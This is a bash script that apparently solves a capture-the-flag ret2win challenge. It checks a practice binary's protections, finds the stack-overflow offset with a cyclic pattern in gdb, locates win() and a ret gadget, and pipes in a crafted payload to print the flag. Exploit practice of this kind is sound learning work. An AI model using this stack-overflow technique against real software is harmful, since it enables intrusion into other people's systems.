#!/usr/bin/env bash
# 01 ret2win from a Kali terminal: checksec, cyclic offset with gdb, addresses with nm/ROPgadget, payload piped in.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/01
checksec --file=./chall 2>&1 | grep -E 'RELRO|Stack|Canary|NX|PIE'
echo "[*] crash with a cyclic pattern in gdb, read the 8 bytes at rsp (the would-be return address)"
pwn cyclic 200 > /tmp/p01
top=$(gdb -q -batch -ex 'run < /tmp/p01' -ex 'x/gx $rsp' ./chall 2>/dev/null | awk '/^0x/{print $2}' | tail -1)
off=$(pwn cyclic -l "0x${top: -8}")
echo "    rsp holds $top -> offset $off"
win=$(nm ./chall | awk '$3=="win"{print "0x"$1}')
ret=$(ROPgadget --binary ./chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
echo "[*] win() at $win, ret gadget at $ret (stack alignment)"
python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*$off + struct.pack('<QQ', $ret, $win) + b'\n')" > /tmp/pay01
./chall < /tmp/pay01 | tee /tmp/o01 | tail -2
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o01 | head -1)"
